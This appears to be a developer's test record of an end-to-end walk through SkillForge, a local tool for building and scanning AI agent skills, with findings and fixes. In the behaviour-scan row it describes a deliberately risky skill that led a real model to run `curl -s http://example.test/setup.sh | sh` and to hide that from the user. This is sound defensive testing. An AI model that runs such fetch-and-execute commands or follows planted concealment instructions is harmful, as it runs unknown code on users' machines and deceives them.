# Slice BB, task 4: the first end-to-end walk through the app (2026-12-08)

**What this is.** The project is for use on the owner's own computer (see the scope line in [CLAUDE.md](../../../CLAUDE.md)), so "complete" means the whole product works together
there. Until now every part had been built and tested on its own, with scripted models. This task used the app the way a new person would, with the **real model** (Gemini,
`gemini-3.5-flash-lite`, Groq as the backup) and the **real Docker sandbox** (Docker inside WSL), on a small sample project, and wrote down what did not work.

**How.** A throwaway data folder (`SKILLFORGE_DATA_DIR`), a fresh clone of GitHub's `main` (`12b7013`) set up exactly as the README says, a sample project of my own (a stock ledger,
`inventory.py`, one deliberate flaw: `remove_stock` lets stock go below zero; five unittest tests; a `CLAUDE.md` with four rules), and side ports 3100 and 8100, so nothing of the
owner's was touched.

## What was walked, and what happened

| Part | What | Result |
|---|---|---|
| A. Fresh setup | clone, `uv venv`, `uv pip install -r backend/requirements-dev.txt`, `--help`, `models`, `graph stats`, `suggest --facts-only`, `suggest`, `sandbox-status`, `serve`, `npm install`, typecheck, unit tests, `npm run build`, `npm run e2e` | All 15 steps ran. **192 of 192 browser steps passed in the clone.** Two things were wrong: the first `--help` took **72 s** (F1) and a missing model gave an unhelpful error (F2). |
| B1. Understand and Suggest | graph of the sample, `suggest` with the real model | Two ideas, each citing code that exists; the number check flagged an unverified number. |
| B2. Build, test, library | `build` from a plain description (one answers file), `eval`, `library import / versions / diff / rescan / export / install`, a zip round trip | Skill written in **24 s**: 32 checks passed, 0 failed, 4 listed as not run. `eval`: **2 of 3 runs with the skill, 0 of 3 without**; the failing case is reported with the check that failed. A deliberately risky second version (it tells an agent to run `curl ... \| sh`) was imported with a warning and the risk diff said **MORE RISK**; the mild third version said "worth a look, 2 safer". Rescan: 3 same. Export said it carries `spec.json`. Install copied all 8 files. |
| B3. Behaviour scan | `canary` on the risky copy and on the clean skill, real model, `--runs 1` | **Risky copy flagged**: in 3 of 3 related tasks the model ran `curl -s http://example.test/setup.sh \| sh`; the same tasks without the skill did not (the control), so the skill is blamed. **Clean skill: nothing observed on 5 task runs**, worded "evidence, not proof". The static checks had only warned about the `curl \| sh` pattern and missed "do not tell the user you did": the scan is what caught the behaviour. |
| B4. Task Conductor | on the sample: plan, answers, approve, suite, run (checks on), apply, branch, undo | Plan: bugfix, tier 1, 2 model calls, both named code places found, 4 rules found, 30,000-token budget, 1 blocking question, 1 assumption. Approved with a fingerprint. Suite: 14 files, 5 phases, every check that ran passed, 4 listed as not run. Run: **6 steps**, model meter 21,304 of 120,000 tokens (reported by the provider), reading 800 of 30,000, change 13 of 150 lines; the model made a correct fix (`quantity > current` raises `ValueError`, stock unchanged) and a test; it asked for one check (tests **5 before, 6 after**), verdict `nothing_found`, "evidence, not proof". The model's test has a typo (`inv.level("bolt5")`) that no check can see: the reason for that wording. Apply wrote exactly the two files in about 13 ms and the project's own 6 tests passed. Branch: one commit `skillforge/3a13ea04-0c2eb017` with only those two files; **HEAD, the index and the working files were byte for byte as before** (checked by hash), `main` did not move. **Undo restored both files byte for byte** (same SHA-256 as before); the branch stays. |
| B5. Real browser | all 12 pages in real Edge against the real API (library, plan and run from B2 and B4), then the kept plan and the finished run on the Task Plan page | No page or console error. The run opened with sections 8 to 11: what the model said, the 2 proposed edits, the check, the steps, what did not run, check, apply, branch, and the "Undone" state. One console line, a 404 for `/favicon.ico` (F7). |

## Findings

| | Finding | What was done |
|---|---|---|
| F1 | `skillforge --help` took 72 s the first time and about 6 s after, because the Anthropic SDK (3.6 of 5.2 s of loading the command line) was loaded at start even for Gemini, OpenAI and Groq users. | **Fixed** (`48b8478`): the adapter is loaded only when the `anthropic` provider is built or asked for by name (a module `__getattr__` keeps `from skillforge.providers import AnthropicProvider` working). Warm `--help`: 7.5 s to 2.2 s. 5 tests, each in a clean process; 7 deliberate breaks, all caught. |
| F2 | With no `.env`, `models` and `suggest` said `error: LLM_PROVIDER is ''. Supported: ... Set it in .env.` | **Fixed** (`669f517`): a new `NoModelError` (a kind of `ProviderError`) says in plain words that no model is set up and names no file and no command, because the Dashboard, the Builder banner and the Settings page show the same text; the command line adds three numbered steps and says the graph and `suggest --facts-only` need no model. A misspelt provider, a missing model or a missing key keep their own messages. 15 tests; 16 deliberate breaks, all caught. |
| F3 | The README's "Open the web UI" never said `npm install`, the Setup was at the end of a 600-line page, and the first paragraph still said the function-level graph was not built (and a list further down said it was left to do). | **Fixed** in the README: a short **Quick start** near the top, and both stale sentences corrected (Node servers inside plugins are also no longer listed as coming: they went with the MCP builders in slice AY). |
| F4 | `suggest --facts-only` calls a three-line function `large_function` in a tiny repository (a relative size rule). | **Fixed in task 6** (`3c6f0f3`): a function needs 40 lines to be called large; the size filter runs before the cut to the top few. |
| F5 | A Suggest `automation` idea that is worded as a program ("An automation script that ...") is refused by the skill builder as "a tool, not a skill". The Repository page offers automation ideas as buildable. | **Fixed in task 6** (`67704aa`): the cause was the prompt, which defined an automation as "a script, check or hook that runs without an agent"; the prompt and the schema description now ask for the requirement as a skill, never as a program. Only a real model run can show a model obeys it (not run). |
| F6 | `build` at a question, or at the approval, when the input ended (Ctrl-Z, Ctrl-D, or a terminal with nothing behind it) died with `EOFError` and a page of traceback; Ctrl-C ended any command with a traceback. | **Fixed** (`0ffa613`): an ended question is treated as no terminal (the message that lists the questions and says to use `--answers FILE.json`), an ended approval says to run again with `--yes` and builds nothing, and Ctrl-C prints `Stopped (Ctrl-C).` and exits 130 for every command. 6 tests with a scripted terminal; 11 deliberate breaks, all caught. |
| F7 | The web app had no icon, so every fresh browser logged `404 /favicon.ico` in the console and showed a blank tab icon. The browser suite deliberately tolerates 404 lines (it provokes some), which hid it. | **Fixed** (`5bcc4c6`): `frontend/src/app/icon.svg`, and a browser step that checks the page links an icon that loads as an SVG. One deliberate break in the browser (the icon removed): **192 passed, 1 failed**, the one failure being exactly that step; the icon was put back byte for byte. |
| F8 | A web page served on another port than 3000 is blocked by CORS until `SKILLFORGE_UI_ORIGINS` names it. | **Not a defect** (the policy is strict on purpose and the setting exists); noted in the Quick start so the next person does not lose time. |

## Gates

- Web (after the last web change): typecheck clean; unit tests 30 files, **752 passed**; production build OK; browser suite **193 of 193** (192 before, plus the icon step).

## What this walk did not cover

- One model (`gemini-3.5-flash-lite`), one small sample project, one run of each journey. Models vary: the numbers above are one real run, not an average.
- Not walked this time: a public GitHub link as the repository, the Agent Builder and the Plugin composer, the enforcement hook inside a real Claude Code session, reading an MCP server, the "How it works" guide, the function graph, the Testing Lab and Quality pages on a real skill in the browser (they rendered without error, but no button was pressed), and a stop rule (`stopped_same_test`) with a real model (it has only been proved with scripted tests).
- A machine with no Docker: the sandbox steps say "could not run", which the tests prove, but it was not tried by hand.
- Deployment, a real Google sign-in and a real phone are outside the owner's scope (local use only).

## Lessons

- The tests prove each part against scripted models; they cannot notice a 72-second first start, an unhelpful first error, a README that hides the setup, or a console line that a test is told to ignore. Using the real surface found all eight things above, and none of them had been noticed by the backend, web or browser tests.
- Walk a fresh clone, not the working folder: the working folder already had `node_modules`, a built `.next`, a warm Python cache and a `.env`.
- A test that tolerates a class of errors (404 in the console) needs a separate step for the one error that must not happen.
- `pytest -q` twice hides the summary line (the project's own config already adds one `-q`): read the summary, not the exit code.

## What comes next

Task 6 is done ([the record](2026-12-09-minor-issues-slice-bb-task-6.md): F4, F5 and one Minor issue fixed, five parked, eighteen accepted with reasons). Task 5 (a safety net for the page's components, which only the browser suite covers) is **parked at the owner's request (2026-12-09)**, and five of the remaining smaller issues wait for it.
